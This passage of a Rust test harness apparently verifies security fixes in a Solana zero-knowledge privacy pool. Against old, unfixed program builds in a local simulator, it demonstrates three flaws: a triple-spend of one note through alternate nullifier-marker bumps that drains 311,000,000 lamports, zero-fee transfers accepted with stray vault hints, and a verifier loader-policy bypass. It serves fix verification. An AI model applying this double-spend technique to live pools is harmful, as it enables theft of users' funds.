    lane_leaves[usize::from(vic_lane)].push(vic_pl.leaf_digest());
    lane_roots_hist[usize::from(vic_lane)].push(trees[usize::from(vic_lane)].root);

    // Ensure every lane has at least 1 leaf so page 0 is populated
    let mut seed_fill = 300u32;
    for l in 0..8usize {
        if lane_leaves[l].is_empty() {
            let cm = note_commitment_24(&derive_owner_key_24(&digest(seed_fill)), 1, M31(1), &digest(seed_fill + 1));
            seed_fill += 2;
            let pl = PairLeafWitness24::single_output(cm).unwrap();
            trees[l] = trees[l].append_one(pl.leaf_digest()).unwrap().0;
            lane_leaves[l].push(pl.leaf_digest());
            lane_roots_hist[l].push(trees[l].root);
        }
    }

    let ckpt0_roots: [Digest24; 8] = core::array::from_fn(|i| trees[i].root);
    let lane_seqs: [u64; 8] = core::array::from_fn(|i| trees[i].next_leaf_index);
    let global_root = pair_forest_global_root_24(&ckpt0_roots);

    let master = PoolV1PairForestMasterV1 {
        bump: master_bump,
        initialized_lane_mask: 0xFF,
        has_checkpoint: true,
        next_checkpoint_sequence: 1,
        identity: PoolIdentityV1 {
            pool: master_key.to_bytes(),
            asset_mint: NATIVE_SOL_ASSET_MINT.to_bytes(),
            token_program: NATIVE_SOL_TOKEN_PROGRAM_ID.to_bytes(),
            deployment_domain: DOMAIN,
            asset_id: M31(1),
        },
        verifier_policy: VerifierPolicyV1 {
            registry_program: REGISTRY.to_bytes(),
            registry_authority: [0; 32],
            policy_binding: POLICY,
            flags: POOL_V1_VERIFIER_POLICY_FLAG_IMMUTABLE_REGISTRY
                | POOL_V1_VERIFIER_POLICY_FLAG_IMMUTABLE_DEPLOYMENT,
        },
        last_checkpoint_lane_sequences: lane_seqs,
    };
    let ckpt0 = PairForestCheckpoint24 {
        master: master_key.to_bytes(),
        deployment_domain: DOMAIN,
        sequence: 0,
        global_root,
        lane_sequences: lane_seqs,
        bump: ckpt0_bump,
    };

    s.set_account(addr(master_key), Account { lamports: 100_000_000, data: encode_pool_v1_pair_forest_master_v1(&master).unwrap().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
    s.set_account(addr(ckpt0_key), Account { lamports: 100_000_000, data: ckpt0.encode().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
    for i in 0..8usize {
        let (lpk, lb) = lanes[i];
        let ls = PairForestLaneState24 { master: master_key.to_bytes(), lane_id: i as u8, bump: lb, tree: trees[i] };
        s.set_account(addr(lpk), Account { lamports: 100_000_000, data: ls.encode().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        let p0 = pool_v1_root_page_address(&POOL, &lpk, 0).0;
        s.set_account(addr(p0), Account { lamports: 100_000_000, data: build_root_page_24(lpk, 0, 0, &lane_roots_hist[i]), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
    }
    // Vault holds 2,000 units (= 2,000,000,000 lamports: 1,000 attacker + 1,000 victim) + rent min
    let vault_init_lamports = 2_000_000_000u64 + 10_000_000u64;
    s.set_account(addr(vault_key), Account { lamports: vault_init_lamports, data: vec![], owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
    s.set_account(addr(DEST), Account { lamports: 10_000_000, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
    s.set_account(addr(PAYOUT), Account { lamports: 10_000_000, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();

    let loader = solana_program::bpf_loader_upgradeable::id();
    let (reg_key, reg_bump) = aspis_pool::registry::pool_v1_verifier_registry_v2_address(&REGISTRY, &master_key);
    let (ent_key, ent_bump) = aspis_pool::registry::pool_v1_verifier_entry_v2_address(&REGISTRY, &master_key, &PROFILE, &RELEASE);
    let (reg_pd, reg_pd_bump) = Pubkey::find_program_address(&[REGISTRY.as_ref()], &loader);
    let (ver_pd, ver_pd_bump) = Pubkey::find_program_address(&[VERIFIER.as_ref()], &loader);
    let reg_bytes = encode_verifier_registry_v2(&VerifierRegistryV2 {
        bump: reg_bump, programdata_bump: reg_pd_bump, flags: POOL_V1_VERIFIER_REGISTRY_FLAG_IMMUTABLE,
        pool: master_key.to_bytes(), authority: [0; 32], policy_binding: POLICY, generation: 1,
        minimum_activation_delay_slots: 1, registry_program: REGISTRY.to_bytes(), loader_program: loader.to_bytes(),
        programdata_address: reg_pd.to_bytes(), executable_hash: [0xa5; 32],
    }).unwrap();
    let ent_bytes = encode_verifier_registry_entry_v2(&VerifierRegistryEntryV2 {
        bump: ent_bump, programdata_bump: ver_pd_bump, status: VerifierEntryStatusV1::Active,
        statement_version: POOL_V1_PAIR_FOREST_TERMINAL_VERSION, pool: master_key.to_bytes(),
        verifier_program: VERIFIER.to_bytes(), profile_binding: PROFILE, release_binding: RELEASE,
        loader_program: loader.to_bytes(), programdata_address: ver_pd.to_bytes(), executable_hash: [0x5a; 32],
        expected_upgrade_authority: [0; 32], activation_slot: 0,
        retirement_slot: POOL_V1_VERIFIER_ENTRY_NO_RETIREMENT_SLOT, policy_binding: POLICY,
    }).unwrap();
    s.set_account(addr(reg_key), Account { lamports: 10_000_000, data: reg_bytes.to_vec(), owner: addr(REGISTRY), executable: false, rent_epoch: 0 }).unwrap();
    s.set_account(addr(ent_key), Account { lamports: 10_000_000, data: ent_bytes.to_vec(), owner: addr(REGISTRY), executable: false, rent_epoch: 0 }).unwrap();
    s.set_account(addr(VCHECK), Account { lamports: 50_000_000, data: vec![0u8; 1768], owner: addr(VERIFIER), executable: false, rent_epoch: 0 }).unwrap();

    // Enumerate valid off-curve bumps for the attacker's SINGLE nullifier under old PDA scheme
    let nullifier = derive_nullifier_24(&atk_nk, &atk_salt);
    let nf_bytes = encode_digest24_canonical(&nullifier);
    let mut valid_bumps: Vec<(u8, Pubkey)> = Vec::new();
    for b in (0..=255u8).rev() {
        if let Ok(pk) = Pubkey::create_program_address(
            &[b"pair_nullifier24", master_key.as_ref(), &nf_bytes[..32], &nf_bytes[32..40], &[b]],
            &POOL,
        ) {
            valid_bumps.push((b, pk));
            if valid_bumps.len() == 5 {
                break;
            }
        }
    }
    ensure!(valid_bumps.len() >= 5, "need at least 5 off-curve bumps");

    let output_lane = pair_forest_output_lane_24(&nullifier).unwrap();
    let lane_key = lanes[usize::from(output_lane)].0;
    let (page_key, page_bump) = pool_v1_root_page_address(&POOL, &lane_key, 0);
    let mem_sibs = compute_lane_merkle_siblings(&lane_leaves[usize::from(atk_lane)], atk_idx as usize, ckpt0_roots[usize::from(atk_lane)])?;
    let super_sibs = compute_super_root_siblings(&ckpt0_roots, usize::from(atk_lane));

    let vault_before = s.get_account(&addr(vault_key)).unwrap().lamports;
    let dest_before = s.get_account(&addr(DEST)).unwrap().lamports;
    let mut spends = Vec::new();

    // F1 Exploit: spend exact same 1,000-unit note 3 times (400 + 37 = 437 each -> 1,311 > 1,000!)
    for attempt_idx in 0..3usize {
        let (use_bump, use_marker) = valid_bumps[attempt_idx];
        let live_lane = PairForestLaneState24::decode(&s.get_account(&addr(lane_key)).unwrap().data).unwrap();
        let snapshot = PairLiveSnapshot24 {
            pool: master_key.to_bytes(), deployment_domain: DOMAIN,
            sequence: live_lane.tree.next_leaf_index, next_pair_index: live_lane.tree.next_leaf_index,
            current_root: live_lane.tree.root, frontier: live_lane.tree.frontier,
        };
        let input_w = PairInputNoteWitness24 {
            nullifier_key: atk_nk, value: 1_000, salt: atk_salt, pair_leaf: atk_pl,
            selected_second: false, membership_siblings: mem_sibs, membership_index: atk_idx as u32,
            input_lane: atk_lane, super_root_siblings: super_sibs,
        };
        let chg_w = OutputNoteWitness24 { owner_key: digest(500 + attempt_idx as u32 * 2), value: 1_000 - 400 - 37, salt: digest(501 + attempt_idx as u32 * 2) };
        let (carrier_data, delivery_digest) = make_carrier_payload(true);
        let pub_w = WithdrawalPublic24 {
            pool: master_key.to_bytes(), deployment_domain: DOMAIN, anchor_sequence: 0,
            anchor_root: ckpt0.global_root, nullifier, asset_id: M31(1), amount: 400,
            destination_token_account: DEST.to_bytes(),
            change_commitment: note_commitment_24(&chg_w.owner_key, chg_w.value, M31(1), &chg_w.salt),
            fee_amount: 37, fee_payout_token_account: PAYOUT.to_bytes(), delivery_digest,
        };
        let (trace, stmt) = build_withdrawal_trace_24(&pub_w, &input_w, &chg_w, snapshot, output_lane, 0).map_err(|_| anyhow!("wtrace"))?;
        let stmt_sha = sha_hex(&stmt.encode_public_bytes().map_err(|_| anyhow!("enc"))?);
        let proof = if let Some(dir) = cache_dir {
            fs::create_dir_all(dir)?;
            let cp = dir.join(format!("unfixed-f1-{attempt_idx}-{}.bin", &stmt_sha[..16]));
            if cp.exists() {
                fs::read(&cp)?
            } else {
                let (p, _, _) = f5w24_prover::prove_f5w24_fixture_with_ranks(&stmt, &trace, Variant::S2, HOST_HASH, &[(attempt_idx as u8) + 1; 32])
                    .map_err(|e| anyhow!("prove: {e:?}"))?;
                fs::write(&cp, &p)?;
                p
            }
        } else {
            let (p, _, _) = f5w24_prover::prove_f5w24_fixture_with_ranks(&stmt, &trace, Variant::S2, HOST_HASH, &[(attempt_idx as u8) + 1; 32])
                .map_err(|e| anyhow!("prove: {e:?}"))?;
            p
        };
        f5w24_one_tx::verify_unobserved(&stmt, &proof, LegacyHashFn(HOST_HASH)).map_err(|e| anyhow!("verify: {e:?}"))?;
        let mut proof_acct = Vec::with_capacity(848 + proof.len());
        proof_acct.extend_from_slice(&stmt.transition.candidate_afterstate.encode());
        proof_acct.extend_from_slice(&proof);
        s.set_account(addr(PROOF_KEY), Account { lamports: 500_000_000, data: proof_acct, owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();

        let req = PairForestTerminalRequest24 {
            verifier_profile: PROFILE, verifier_release: RELEASE, pool: POOL.to_bytes(),
            output_lane, checkpoint_sequence: 0, payment: stmt.payment,
        };
        let mut ix_data = req.encode().unwrap().to_vec();
        ix_data.extend_from_slice(&[page_bump, 0u8, use_bump, 0u8, vault_bump]);
        let pool_ix = Instruction {
            program_id: addr(POOL),
            accounts: vec![
                meta(master_key, false, false), meta(ckpt0_key, false, false),
                meta(lane_key, false, true), meta(page_key, false, true),
                meta(use_marker, false, true), meta(payer_pk, true, true),
                meta(SYSTEM, false, false), meta(reg_key, false, false),
                meta(ent_key, false, false), meta(VERIFIER, false, false),
                meta(PROOF_KEY, false, false), meta(vault_key, false, true),
                meta(DEST, false, true), meta(PAYOUT, false, true),
                meta(VCHECK, false, false), meta(solana_program::sysvar::instructions::ID, false, false),
            ],
            data: ix_data,
        };
        let carrier_ix = Instruction {
            program_id: addr(Pubkey::new_from_array(POOL_V1_DELIVERY_CARRIER_PROGRAM)),
            accounts: vec![meta(payer_pk, true, false)],
            data: carrier_data,
        };
        let cu = send_signed_tx(&mut s, &[carrier_ix, pool_ix], &[&payer], STRICT_LIMIT)
            .map_err(|e| anyhow!("{label} F1 exploit spend #{} unexpectedly failed: {e}", attempt_idx + 1))?;
        let v_now = s.get_account(&addr(vault_key)).unwrap().lamports;
        let d_now = s.get_account(&addr(DEST)).unwrap().lamports;
        println!("  [{label}] F1 EXPLOIT spend #{}: bump={}, CU={}, vault_out={}, dest_in={}",
            attempt_idx + 1, use_bump, cu, vault_before - v_now, d_now - dest_before);
        spends.push(serde_json::json!({
            "spend": attempt_idx + 1,
            "marker_bump": use_bump,
            "cu": cu,
            "cumulative_vault_outflow_lamports": vault_before - v_now,
            "cumulative_dest_inflow_lamports": d_now - dest_before,
        }));
    }
    let stolen_lamports = (vault_before - s.get_account(&addr(vault_key)).unwrap().lamports)
        .saturating_sub(1_000_000_000);
    ensure!(stolen_lamports == 311_000_000, "{label}: expected 311_000_000 stolen lamports, got {stolen_lamports}");

    // F4 check on old ELF: 4th spend as zero-fee private transfer with NON-ZERO unused vault hints [0xAA, 0xBB]
    let (use_bump_4, use_marker_4) = valid_bumps[3];
    let live_lane = PairForestLaneState24::decode(&s.get_account(&addr(lane_key)).unwrap().data).unwrap();
    let snapshot = PairLiveSnapshot24 {
        pool: master_key.to_bytes(), deployment_domain: DOMAIN,
        sequence: live_lane.tree.next_leaf_index, next_pair_index: live_lane.tree.next_leaf_index,
        current_root: live_lane.tree.root, frontier: live_lane.tree.frontier,
    };
    let input_w = PairInputNoteWitness24 {
        nullifier_key: atk_nk, value: 1_000, salt: atk_salt, pair_leaf: atk_pl,
        selected_second: false, membership_siblings: mem_sibs, membership_index: atk_idx as u32,
        input_lane: atk_lane, super_root_siblings: super_sibs,
    };
    let rec_w = OutputNoteWitness24 { owner_key: digest(600), value: 600, salt: digest(601) };
    let chg_w = OutputNoteWitness24 { owner_key: digest(602), value: 400, salt: digest(603) };
    let (tr_carrier_data, tr_delivery_digest) = make_carrier_payload(false);
    let pub_t = PrivateTransferPublic24 {
        pool: master_key.to_bytes(), deployment_domain: DOMAIN, anchor_sequence: 0,
        anchor_root: ckpt0.global_root, nullifier, asset_id: M31(1),
        recipient_commitment: note_commitment_24(&rec_w.owner_key, rec_w.value, M31(1), &rec_w.salt),
        change_commitment: note_commitment_24(&chg_w.owner_key, chg_w.value, M31(1), &chg_w.salt),
        fee_amount: 0, fee_payout_token_account: [0u8; 32], delivery_digest: tr_delivery_digest,
    };
    let (trace_t, stmt_t) = build_transfer_trace_24(&pub_t, &input_w, &rec_w, &chg_w, snapshot, output_lane, 0).map_err(|_| anyhow!("ttrace"))?;
    let stmt_t_sha = sha_hex(&stmt_t.encode_public_bytes().map_err(|_| anyhow!("enc"))?);
    let proof_t = if let Some(dir) = cache_dir {
        let cp = dir.join(format!("unfixed-f4-{}.bin", &stmt_t_sha[..16]));
        if cp.exists() {
            fs::read(&cp)?
        } else {
            let (p, _, _) = f5w24_prover::prove_f5w24_fixture_with_ranks(&stmt_t, &trace_t, Variant::S2, HOST_HASH, &[4u8; 32])
                .map_err(|e| anyhow!("prove t: {e:?}"))?;
            fs::write(&cp, &p)?;
            p
        }
    } else {
        let (p, _, _) = f5w24_prover::prove_f5w24_fixture_with_ranks(&stmt_t, &trace_t, Variant::S2, HOST_HASH, &[4u8; 32])
            .map_err(|e| anyhow!("prove t: {e:?}"))?;
        p
    };
    let mut proof_acct_t = Vec::with_capacity(848 + proof_t.len());
    proof_acct_t.extend_from_slice(&stmt_t.transition.candidate_afterstate.encode());
    proof_acct_t.extend_from_slice(&proof_t);
    s.set_account(addr(PROOF_KEY), Account { lamports: 500_000_000, data: proof_acct_t, owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
    let tr_req = PairForestTerminalRequest24 {
        verifier_profile: PROFILE, verifier_release: RELEASE, pool: POOL.to_bytes(),
        output_lane, checkpoint_sequence: 0, payment: stmt_t.payment,
    };
    let mut tr_ix_data = tr_req.encode().unwrap().to_vec();
    tr_ix_data.extend_from_slice(&[page_bump, 0u8, use_bump_4, 0xAA, 0xBB]);
    let tr_pool_ix = Instruction {
        program_id: addr(POOL),
        accounts: vec![
            meta(master_key, false, false), meta(ckpt0_key, false, false),
            meta(lane_key, false, true), meta(page_key, false, true),
            meta(use_marker_4, false, true), meta(payer_pk, true, true),
            meta(SYSTEM, false, false), meta(reg_key, false, false),
            meta(ent_key, false, false), meta(VERIFIER, false, false),
            meta(PROOF_KEY, false, false), meta(VCHECK, false, false),
            meta(solana_program::sysvar::instructions::ID, false, false),
        ],
        data: tr_ix_data,
    };
    let tr_carrier_ix = Instruction {
        program_id: addr(Pubkey::new_from_array(POOL_V1_DELIVERY_CARRIER_PROGRAM)),
        accounts: vec![meta(payer_pk, true, false)],
        data: tr_carrier_data.clone(),
    };
    let (f4_accepted, f4_cu) = match send_signed_tx(&mut s, &[tr_carrier_ix.clone(), tr_pool_ix], &[&payer], STRICT_LIMIT) {
        Ok(cu) => {
            println!("  [{label}] F4 UNFIXED CONFIRMED: zero-fee transfer with non-zero hints [0xAA,0xBB] ACCEPTED (CU={cu})");
            (true, Some(cu))
        }
        Err(e) => {
            println!("  [{label}] F4 check: zero-fee transfer with non-zero hints [0xAA,0xBB] rejected ({})", e.chars().take(120).collect::<String>());
            (false, None)
        }
    };
    if label == "rejected-V2-PIN-2" {
        ensure!(f4_accepted, "{label}: expected F4 non-zero hints to be accepted on rejected V2-PIN-2 ELF");
    }

    // F2 check on old ELF: load VERIFIER under BPFLoader2 (policy mismatch under IMMUTABLE_DEPLOYMENT);
    // on unfixed ELF, Pool DOES NOT reject with InvalidVerifierProgramAccount (0x41532027), instead it
    // invokes VERIFIER CPI (reaching InvalidVerifierReturnData 0x4153202d from bad_ret_verifier)!
    let (use_bump_5, use_marker_5) = valid_bumps[4];
    s.add_program_with_loader(addr(VERIFIER), bad_ret_elf, addr(solana_program::bpf_loader::id()))
        .map_err(|e| anyhow!("{e:?}"))?;
    let mut f2_ix_data = tr_req.encode().unwrap().to_vec();
    f2_ix_data.extend_from_slice(&[page_bump, 0u8, use_bump_5, 0u8, 0u8]);
    let f2_pool_ix = Instruction {
        program_id: addr(POOL),
        accounts: vec![
            meta(master_key, false, false), meta(ckpt0_key, false, false),
            meta(lane_key, false, true), meta(page_key, false, true),
            meta(use_marker_5, false, true), meta(payer_pk, true, true),
            meta(SYSTEM, false, false), meta(reg_key, false, false),
            meta(ent_key, false, false), meta(VERIFIER, false, false),
            meta(PROOF_KEY, false, false), meta(VCHECK, false, false),
            meta(solana_program::sysvar::instructions::ID, false, false),
        ],
        data: f2_ix_data,
    };
    let f2_err = send_signed_tx(&mut s, &[tr_carrier_ix, f2_pool_ix], &[&payer], STRICT_LIMIT)
        .err()
        .ok_or_else(|| anyhow!("{label}: expected bad_ret_verifier to fail at Stage 4"))?;
    let f2_invoked_verifier = f2_err.contains(&format!("{} invoke [2]", VERIFIER));
    let f2_rejected_loader = f2_err.contains("0x41532027") || f2_err.contains("1095966759");
    ensure!(
        f2_invoked_verifier && !f2_rejected_loader,
        "{label} F2 unfixed check: expected verifier CPI to execute without loader rejection, got {f2_err}"
    );
    println!("  [{label}] F2 UNFIXED CONFIRMED: BPFLoader2 verifier bypassed owner check and invoked CPI!");

    Ok(serde_json::json!({
        "label": label,
        "pool_elf_sha256": sha_hex(old_pool_elf),
        "f1_triple_spend_succeeded": true,
        "f1_stolen_victim_lamports": stolen_lamports,
        "f1_spends": spends,
        "f4_nonzero_vault_hints_accepted": f4_accepted,
        "f4_cu": f4_cu,
        "f2_policy_loader_mismatch_bypassed": f2_invoked_verifier && !f2_rejected_loader,
    }))
}

fn main() -> Result<()> {
    ensure!(!cfg!(debug_assertions), "release build required");
    let args: Vec<String> = std::env::args().collect();
    ensure!(args.len() >= 2, "usage: v2_pin2_probes <worst|unfixed> ...");
    match args[1].as_str() {
        "worst" => {
            ensure!(args.len() >= 6, "usage: v2_pin2_probes worst <pool.so> <verifier.so> <noop.so> <out.json>");
            let pool_elf = fs::read(&args[2])?;
            let verifier_elf = fs::read(&args[3])?;
            let noop_elf = fs::read(&args[4])?;
            let out_path = &args[5];
            let worst = run_worst_lifecycle_cu(&pool_elf, &verifier_elf, &noop_elf)?;
            let out = serde_json::json!({
                "pool_elf_sha256": sha_hex(&pool_elf),
                "verifier_elf_sha256": sha_hex(&verifier_elf),
                "worst_lifecycle_cu": worst,
            });
            fs::write(out_path, serde_json::to_string_pretty(&out)? + "\n")?;
            println!("WORST LIFECYCLE PROBES COMPLETE -> {out_path}");
        }
        "unfixed" => {
            ensure!(args.len() >= 8, "usage: v2_pin2_probes unfixed <rejected_pin2.so> <v2_pin1.so> <verifier.so> <noop.so> <bad_ret.so> <out.json> [cache_dir]");
            let rej_elf = fs::read(&args[2])?;
            let pin1_elf = fs::read(&args[3])?;
            let verifier_elf = fs::read(&args[4])?;
            let noop_elf = fs::read(&args[5])?;
            let bad_ret_elf = fs::read(&args[6])?;
            let out_path = &args[7];
            let cache_dir = args.get(8).map(|s| Path::new(s.as_str()));
            let rej_res = run_old_elf_f1_f2_f4_exploit("rejected-V2-PIN-2", &rej_elf, &verifier_elf, &noop_elf, &bad_ret_elf, cache_dir)?;
            let pin1_res = run_old_elf_f1_f2_f4_exploit("V2-PIN-1", &pin1_elf, &verifier_elf, &noop_elf, &bad_ret_elf, cache_dir)?;
            let out = serde_json::json!({
                "verifier_elf_sha256": sha_hex(&verifier_elf),
                "rejected_v2_pin2": rej_res,
                "v2_pin1": pin1_res,
            });
            fs::write(out_path, serde_json::to_string_pretty(&out)? + "\n")?;
            println!("UNFIXED + V2-PIN-1 EXPLOIT VERIFICATION COMPLETE -> {out_path}");
        }
        other => return Err(anyhow!("unknown mode {other}")),
    }
    Ok(())
}
